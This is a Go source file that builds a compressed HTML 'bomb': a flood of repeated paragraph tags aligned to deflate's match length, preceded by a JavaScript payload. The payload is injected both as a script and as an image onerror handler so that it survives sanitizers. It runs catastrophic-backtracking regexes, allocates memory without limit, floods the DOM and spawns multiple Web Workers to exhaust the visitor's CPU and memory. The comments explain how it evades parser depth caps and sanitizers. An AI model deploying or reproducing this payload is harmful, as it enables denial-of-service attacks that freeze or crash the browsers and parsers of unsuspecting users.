package main

import (
	"fmt"
	"io"
	"strings"
)

const (
	// Every repetition of the unit is parsed as one more paragraph, plus an
	// inter-element newline node. Paragraphs close each other, so the open
	// element stack stays flat and parsers with a depth cap still consume the
	// whole document. The newline also feeds line-oriented defenses.
	htmlPrefixBase = `<!doctype html><html><head><title>.</title></head><body>`
	payloadUnit    = "<p>\n"

	payloadUnitLength = 4
	// Align the repeated body to 516 bytes, the least common multiple of the
	// unit length and deflate's maximum match length of 258, so both encoders
	// see whole repetitions.
	payloadAlignment = 516

	minCopyLength = 2118

	// The hooks run before the first unit, so browsers start them while the
	// flood is still arriving while plain parsers only record a script element,
	// an image and their text. The script is the capable path; the image uses a
	// broken data URL, so its handler fires with no extra request, as a fallback
	// for sanitizers that strip scripts but keep event handlers.
	attackScript = `(function(){
if(window.__bomb)return;window.__bomb=1;
var re=/(a+)+$/,sample='a'.repeat(30)+'b',hold=[];
var started=performance.now();
while(performance.now()-started<600){re.test(sample);try{hold.push(new Uint8Array(1048576));if(hold.length>192)hold.shift();}catch(e){hold.length=0;}}
function busy(){
try{
var frag=document.createDocumentFragment(),i=0;
for(;i<3000;i++)frag.appendChild(document.createElement('p'));
document.body.appendChild(frag);
document.body.offsetHeight;
re.test(sample);
try{hold.push(new Uint8Array(1048576));if(hold.length>192)hold.shift();}catch(e){hold.length=0;}
}catch(e){}
requestAnimationFrame(busy);
}
requestAnimationFrame(busy);
if(typeof Worker!=='undefined'&&typeof Blob!=='undefined'&&self.URL&&URL.createObjectURL){
try{
var src='var re=/(a+)+$/,s="a".repeat(28)+"b",h=[],b=new Uint8Array(4194304),m=0;function j(){m=(m+1)%3;if(m===1){for(var i=0;i<8;i++)re.test(s);}else if(m===2&&self.crypto&&crypto.subtle){for(var i=0;i<10;i++)self.crypto.subtle.digest("SHA-256",b);}else{try{h.push(new Uint8Array(4194304));if(h.length>96)h.shift();}catch(e){h.length=0;}}setTimeout(j,0);}j();';
var u=URL.createObjectURL(new Blob([src],{type:'text/javascript'})),n=Math.min(8,navigator.hardwareConcurrency||4);
window.__workers=window.__workers||[];
for(var w=0;w<n;w++){try{window.__workers.push(new Worker(u));}catch(e){break;}}
}catch(e){}
}
})();`
)

var (
	// The hooks belong to the prefix rather than a unit, so their length can
	// vary freely and the padding always realigns the body behind them.
	htmlPrefix = htmlPrefixBase + "<script>" + attackScript + "</script><img src=\"data:image/png;base64,AA\" onerror=\"" + escapeAttribute(attackScript) + "\">"

	minPayloadSize = uint64(len(htmlPrefix) + payloadAlignment - 1 + payloadUnitLength + minCopyLength)
)

type payloadReader struct {
	prefix    string
	size      uint64
	read      uint64
	unitIndex int
}

func newPayloadReader(size uint64) *payloadReader {
	return &payloadReader{prefix: htmlPrefixFor(size), size: size}
}

func (r *payloadReader) Read(destination []byte) (int, error) {
	if r.read == r.size {
		return 0, io.EOF
	}

	length := min(uint64(len(destination)), r.size-r.read)

	for index := range int(length) {
		position := r.read + uint64(index)

		if position < uint64(len(r.prefix)) {
			destination[index] = r.prefix[position]

			continue
		}

		destination[index] = payloadUnit[r.unitIndex]
		r.unitIndex++

		if r.unitIndex == len(payloadUnit) {
			r.unitIndex = 0
		}
	}

	r.read += length

	return int(length), nil
}

func htmlPrefixFor(size uint64) string {
	// Pad so the repeated body is a whole number of aligned units and the
	// document ends with a complete unit instead of a truncated one.
	padding := (size - uint64(len(htmlPrefix)) - payloadUnitLength) % payloadAlignment

	return htmlPrefix + strings.Repeat(" ", int(padding)) + payloadUnit
}

func validatePayloadSize(size uint64) error {
	if size < minPayloadSize {
		return fmt.Errorf("decoded size must be at least %d bytes", minPayloadSize)
	}

	return nil
}

func escapeAttribute(value string) string {
	return strings.NewReplacer("&", "&amp;", "\"", "&quot;").Replace(value)
}
